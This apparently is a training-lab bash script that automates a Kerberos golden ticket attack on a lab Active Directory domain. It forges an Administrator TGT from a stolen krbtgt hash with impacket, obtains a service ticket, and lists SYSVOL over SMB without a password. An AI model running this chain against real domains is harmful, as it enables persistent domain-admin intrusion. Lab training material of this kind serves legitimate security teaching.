#!/usr/bin/env bash
# Lab 07 - Golden ticket: forge a TGT with the krbtgt key and use it.
#
# Playbook: section 5 (credential access) and section 8 (persistence).
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
# shellcheck source=../_lib.sh
source "$(dirname "$HERE")/_lib.sh"

LAB_ID="07"
LAB_SLUG="golden-ticket"
LAB_TITLE="Golden ticket: forging a TGT with the krbtgt key"
LAB_SECTIONS="5,8"
evidence_init "$HERE/evidence"
require_lab

WORK="$HERE/work"
mkdir -p "$WORK"
rm -f "$WORK"/*.ccache 2>/dev/null || true

HASHES="$ROOT/labs/06-dcsync/evidence/02-hashes.json"
KRBTGT="$(json_get "$HASHES" accounts.krbtgt.nt 2>/dev/null || true)"
SID="$(cat "$ROOT/labs/06-dcsync/evidence/03-domain-sid.txt" 2>/dev/null || true)"
[ -n "$SID" ] || SID="$(domain_sid)"
echo "[*] krbtgt NT hash: ${KRBTGT:-MISSING}"

if [ -z "$KRBTGT" ] || [ -z "$SID" ]; then
  check_fail "krbtgt key available" "lab 06 evidence is missing; run labs in order"
  finish_lab "Could not forge a golden ticket without the krbtgt key."
  exit 1
fi

{
  banner "7.1 Forge a TGT for the built-in Administrator (RID 500)"
  echo "[*] no request is sent to the KDC in this step"
  echo "[*] domain    : $REALM"
  echo "[*] domain SID: $SID"
  echo "[*] groups    : 512,513,518,519,520 (Domain Admins, Domain Users, Schema Admins, Enterprise Admins, Group Policy Creators)"
  echo
  ( cd "$WORK" && imp ticketer \
      -nthash "$KRBTGT" \
      -domain-sid "$SID" \
      -domain "$REALM" \
      -user-id 500 \
      -groups "512,513,518,519,520" \
      -duration 87600 \
      Administrator 2>&1 ) || true
  echo
  ls -l "$WORK"/*.ccache 2>/dev/null || echo "[!] no ccache written"
} 2>&1 | tee "$EVIDENCE/01-forge.txt"

TGT_CC="$WORK/Administrator.ccache"
if [ -f "$TGT_CC" ]; then
  check_pass "Golden ticket written offline" "Administrator.ccache created from the krbtgt hash"
else
  check_fail "Golden ticket written offline" "ticketer did not write a ccache"
fi

{
  banner "7.2 Inspect the forged TGT (text summary only)"
  if [ -f "$TGT_CC" ]; then
    "$PYTHON" "$ROOT/tools/parse_ccache.py" "$TGT_CC" \
      --json-out "$EVIDENCE/02-forged-tgt.json" 2>&1 || true
  fi
} 2>&1 | tee "$EVIDENCE/02-forged-tgt.txt"

if grep -qi 'krbtgt/LAB.LOCAL' "$EVIDENCE/02-forged-tgt.txt"; then
  check_pass "Forged cache contains a TGT" "server principal krbtgt/LAB.LOCAL"
else
  check_fail "Forged cache contains a TGT" "no krbtgt credential in the cache"
fi

{
  banner "7.3 Present the forged TGT to the KDC"
  echo "[*] asking the real KDC for a service ticket using a TGT it never issued"
  KRB5CCNAME="$TGT_CC" imp getST -k -no-pass -dc-ip "$DC_IP" \
    -spn "HOST/$DC_HOST" -altservice cifs "$DOMAIN/Administrator" 2>&1 || true
  echo
  ls -l "$WORK"/*.ccache 2>/dev/null
} 2>&1 | tee "$EVIDENCE/03-getst.txt"

ST_CC="$(find "$WORK" -maxdepth 1 -name '*.ccache' ! -name 'Administrator.ccache' | head -n1)"
if [ -n "$ST_CC" ]; then
  {
    banner "7.4 Service ticket issued by the KDC for the forged identity"
    "$PYTHON" "$ROOT/tools/parse_ccache.py" "$ST_CC" \
      --json-out "$EVIDENCE/04-service-ticket.json" 2>&1 || true
  } 2>&1 | tee "$EVIDENCE/04-service-ticket.txt"
  if grep -qi 'cifs/dc01.lab.local' "$EVIDENCE/04-service-ticket.txt"; then
    check_pass "KDC accepted the forged TGT" "it issued a cifs/DC01 service ticket for Administrator"
  else
    check_fail "KDC accepted the forged TGT" "no cifs service ticket in the output cache"
  fi
else
  check_fail "KDC accepted the forged TGT" "getST produced no service ticket"
fi

{
  banner "7.5 Authenticate to SMB with the forged identity"
  printf 'shares\nuse sysvol\nls\n' > "$WORK/cmds.txt"
  if [ -n "$ST_CC" ]; then
    KRB5CCNAME="$ST_CC" imp smbclient -k -no-pass -dc-ip "$DC_IP" \
      "$DOMAIN/Administrator@$DC_HOST" -inputfile "$WORK/cmds.txt" 2>&1 || true
  else
    echo "[!] no service ticket cache to use"
  fi
} 2>&1 | tee "$EVIDENCE/05-smb-access.txt"

if grep -qiE 'Policies|lab\.local' "$EVIDENCE/05-smb-access.txt"; then
  check_pass "Forge-and-access chain complete" "SYSVOL enumerated over Kerberos with no password"
else
  check_fail "Forge-and-access chain complete" "SMB session with the golden ticket did not enumerate a share"
fi

finish_lab "Forged a TGT from the krbtgt hash, had the KDC issue a service ticket for it, and enumerated SYSVOL without a password."
